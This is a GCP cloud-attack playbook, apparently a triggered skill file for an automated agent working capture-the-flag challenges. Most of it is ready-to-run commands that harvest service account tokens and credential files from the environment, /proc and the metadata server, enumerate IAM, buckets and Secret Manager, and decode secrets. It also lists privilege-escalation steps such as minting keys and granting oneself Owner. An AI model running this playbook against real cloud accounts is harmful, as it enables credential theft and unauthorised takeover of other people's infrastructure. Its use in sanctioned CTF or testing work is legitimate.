---
id: cloud/gcp-attack
title: GCP Cloud Attack & Service Account Abuse
domain: cloud
tags: [gcp, google-cloud, metadata, service-account, gcs, iam, gcloud, cloud-functions, gke, secretmanager]
triggers: [gcp, google, metadata.google.internal, service account, gcs, bucket, iam, gcloud, cloud function, gke]
summary: Harvest GCP service account tokens from metadata/env, enumerate GCS/IAM/Secret Manager/Cloud Functions, and escalate privileges to capture flags.
---
# GCP Cloud Attack & Service Account Abuse

## 1. Harvest Credentials
```bash
env | rg -i 'GOOGLE_|GCP_|GCLOUD|SERVICE_ACCOUNT|PROJECT'
ls -la ~/.config/gcloud/ /root/.config/gcloud/ 2>/dev/null
cat /proc/1/environ | tr '\0' '\n' | rg -i 'GOOGLE_|TOKEN|KEY'
```
**Metadata server** (must send `Metadata-Flavor: Google`):
```bash
MD=http://metadata.google.internal/computeMetadata/v1
curl -s -H 'Metadata-Flavor: Google' $MD/instance/service-accounts/
curl -s -H 'Metadata-Flavor: Google' $MD/instance/service-accounts/default/token
curl -s -H 'Metadata-Flavor: Google' $MD/instance/service-accounts/default/scopes
curl -s -H 'Metadata-Flavor: Google' $MD/project/project-id
curl -s -H 'Metadata-Flavor: Google' $MD/instance/attributes/?recursive=true
curl -s -H 'Metadata-Flavor: Google' $MD/instance/service-accounts/default/identity?audience=https://example.com
```
- Also try `http://169.254.169.254/computeMetadata/v1/...` if hostname doesn't resolve.
- Parse token JSON: `TOKEN=$(... | jq -r .access_token)`; decode JWT payload for `email`, `scope`, `exp`.
- Check `GOOGLE_APPLICATION_CREDENTIALS` file path; read service account JSON key; check `~/.config/gcloud/application_default_credentials.json`, `credentials.db`, `access_tokens.db`.
- GKE Workload Identity: `/var/run/secrets/tokens/gcp-ksa/token` (or configured path) can be exchanged via STS (`https://sts.googleapis.com/v1/token`) then IAM Credentials API.

## 2. Enumerate with REST (or `gcloud`/`gsutil` if installed)
```bash
curl -s -H "Authorization: Bearer $TOKEN" 'https://cloudresourcemanager.googleapis.com/v1/projects' | jq '.projects[] | {projectId,name}'
curl -s -H "Authorization: Bearer $TOKEN" 'https://www.googleapis.com/oauth2/v1/tokeninfo?access_token='$TOKEN
curl -s -H "Authorization: Bearer $TOKEN" 'https://iam.googleapis.com/v1/projects/<project>/serviceAccounts'
curl -s -H "Authorization: Bearer $TOKEN" 'https://storage.googleapis.com/storage/v1/b?project=<project>'
```
- If `gcloud` exists (`which gcloud`), `gcloud auth list`, `gcloud projects list`, `gcloud storage buckets list`, `gcloud iam service-accounts list`, `gcloud secrets list`.
- Check service account permissions:
```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  'https://cloudresourcemanager.googleapis.com/v1/projects/<project>:testIamPermissions' \
  -d '{"permissions":["storage.buckets.list","storage.objects.get","iam.serviceAccountKeys.create","secretmanager.versions.access","compute.instances.list","cloudfunctions.functions.list"]}'
```
- List bucket objects (GCS JSON API):
```bash
curl -s -H "Authorization: Bearer $TOKEN" 'https://storage.googleapis.com/storage/v1/b/<bucket>/o?maxResults=100' | jq -r '.items[].name'
curl -s -H "Authorization: Bearer $TOKEN" 'https://storage.googleapis.com/download/storage/v1/b/<bucket>/o/<urlencoded-object>?alt=media' -o artifacts/gcs_obj
```

## 3. High-Value Resources
- **GCS buckets**: list all accessible buckets, download objects, search for flags/configs/backups/Terraform state; check public buckets via `https://storage.googleapis.com/<bucket>` (no auth) first.
- **Secret Manager**:
```bash
curl -s -H "Authorization: Bearer $TOKEN" 'https://secretmanager.googleapis.com/v1/projects/<project>/secrets' | jq '.secrets[].name'
curl -s -H "Authorization: Bearer $TOKEN" 'https://secretmanager.googleapis.com/v1/projects/<project>/secrets/<name>/versions/latest:access' | jq -r '.payload.data' | base64 -d
```
- **Cloud Functions / Cloud Run**: list functions (`cloudfunctions.googleapis.com/v1/projects/<p>/locations/-/functions`), get source code via `sourceUploadUrl`/GCS or Artifact Registry; check env vars and labels.
- **Compute**: `compute.googleapis.com/compute/v1/projects/<p>/zones/-/instances`; metadata/startup-script often has secrets.
- **IAM privilege escalation**:
  - `iam.serviceAccountKeys.create` -> create persistent key for a privileged SA.
  - `iam.serviceAccounts.actAs` + `cloudfunctions.functions.create`/`compute.instances.create` -> deploy function/VM with privileged SA.
  - `resourcemanager.projects.setIamPolicy` -> grant self Owner.
  - `iam.serviceAccounts.getAccessToken` / `signBlob` -> mint token for higher-priv SA.
  - GKE: `container.clusters.getCredentials` -> kubeconfig -> see `cloud/kubernetes-attack`.
- **GKE metadata**: node SA may have broad scopes (`cloud-platform`); check `scopes` endpoint and workload metadata.

## 4. Flag Hunting
- Search GCS objects, Secret Manager payloads, function env/source, VM startup-script, Cloud SQL exports, Artifact Registry images, Terraform state buckets, and logs (`logging.googleapis.com`).
- Look for the challenge's flag format (e.g. `flag{...}` or a custom prefix); also decode base64 in secrets/env.

## Pitfalls
- Metadata requests without `Metadata-Flavor: Google` return 403; metadata server may be blocked by firewall (check `curl -v`).
- Access token audience/scope matters; `gcloud auth application-default` may have narrower scopes.
- Project IDs are strings, not numbers; extract from metadata/projects API.
- Record SA email, project, scopes, and flag path in `facts.jsonl`.
